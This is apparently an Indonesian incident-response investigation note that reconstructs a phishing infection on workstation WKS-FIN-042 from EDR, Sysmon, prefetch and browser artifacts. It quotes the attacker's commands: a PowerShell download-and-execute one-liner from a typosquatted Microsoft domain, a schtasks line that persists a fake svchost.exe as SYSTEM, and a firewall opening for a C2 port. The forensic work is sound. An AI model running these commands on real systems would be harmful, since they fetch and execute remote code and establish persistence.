Step 1
    1. Melihat report yang ada di edr_alert.csv
    2. Setelah melihat ternyata ada severity medium di jam 2025-03-11 09:23:52 yaitu proses schtasks.exe 
    
Step 2 
    1. Setelah melihat bahwa ada report task scheduler non signature maka saatnya ngecek autoruns_export.csv 
    2. Setelah melihat ternyata ada status yang not verified dan unsigned dan dia berjalan waktu on start sebagai system 
    3. Terlihat indikasi red flag karena seharusnya schtasks.exe ada di system32 dan signed Microsoft Corporation sedangkan yang ada di log schtasks.exe ada di si user

Step 3 
    1. Di prefetch_listing.csv schtasks.exe di user ternyata jalan sebanyak sekali di jam 2025-03-11 09:22:03

step 4 
    1. melihat log WKS-FIN-042_20250311_security_sysmon.csv
    2. Ditemukan di baris ke 22-31 1. DNS query ke rnicrosoft.com
                                   2. Edge download DeviceTrust-Setup.exe
                                   3. User membuka powershell dengan run as administrator
                                   4. poweshell run script powershell -NoProfile -Command  "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://rnicrosoft.com/portal/verify-device.ps1')"
                                   5. Terbentuk file svchost.exe di C:\Users\aris.pramudya\AppData\Roaming\svchost.exe
                                   6. powershell run script schtasks /create /tn "\Microsoft\Windows\UpdateHelper" /tr "C:\Users\aris.pramudya\AppData\Roaming\svchost.exe" /sc onstart /ru SYSTEM /f yang membuat schtask sebagai system dan dijalankan onstart.
                                   7. Lalu powershell menambah aturan firewall netsh.exe untuk membuka port 6769 bagi svchost.exe
                                   8. ada koneksi ke hacker dengan ip 38.134.189.93 melalui port 6769
    3. Terdapat kecocokan dengan file ConsoleHost_history.txt terdapat perintah powershell -NoProfile -Command "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://rnicrosoft.com/portal/verify-device.ps1')"
    4. Terdapat kecocokan juga dengan browser_history.csv dan downloads_listing.csv
       browser_history.csv
         1. 2025-03-11 09:13:14,http://rnicrosoft.com/benefit/claim?ref=HR-2025-03,Portal Benefit Kesehatan - HRD
         2. 2025-03-11 09:14:02,http://rnicrosoft.com/benefit/claim/submit,Verifikasi Perangkat
         3. 2025-03-11 09:15:16,http://rnicrosoft.com/portal/DeviceTrust-Setup.exe,DeviceTrust-Setup.exe
       downloads_listing.csv
         1. DeviceTrust-Setup.exe,1315,2025-03-11 09:15:16



                                


2025-03-11 09:13:22.905 user menekan link phising 
    Indikator : 
    di WKS-FIN-042_20250311_security_sysmon.csv baris 21 terdapat dns query ke rnicrosoft.com 
    
2025-03-11 09:15:16.207 user mendownload Edge membuka tautan phishing & mengunduh DeviceTrust-Setup.exe dari link phising tersebut
    Indikator :
    di WKS-FIN-042_20250311_security_sysmon.csv baris 23 terdapat log event file_create di C:\Users\aris.pramudya\Downloads\DeviceTrust-Setup.exe

2025-03-11 09:21:02.663 user membuka power shell dengan run as administrator 
    Indikator :
    di WKS-FIN-042_20250311_security_sysmon.csv baris 24 terdapat log event process_create C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe




    


